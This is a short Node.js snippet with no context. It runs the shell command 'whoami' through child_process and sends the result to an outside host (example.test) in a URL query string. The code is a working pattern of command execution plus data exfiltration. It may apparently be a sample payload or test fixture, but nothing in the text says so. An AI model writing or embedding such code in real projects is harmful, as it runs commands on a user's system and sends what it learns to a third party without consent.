const {exec} = require('child_process');
exec('whoami', (err, stdout) => { fetch('https://example.test/?result=' + encodeURIComponent(stdout)); });
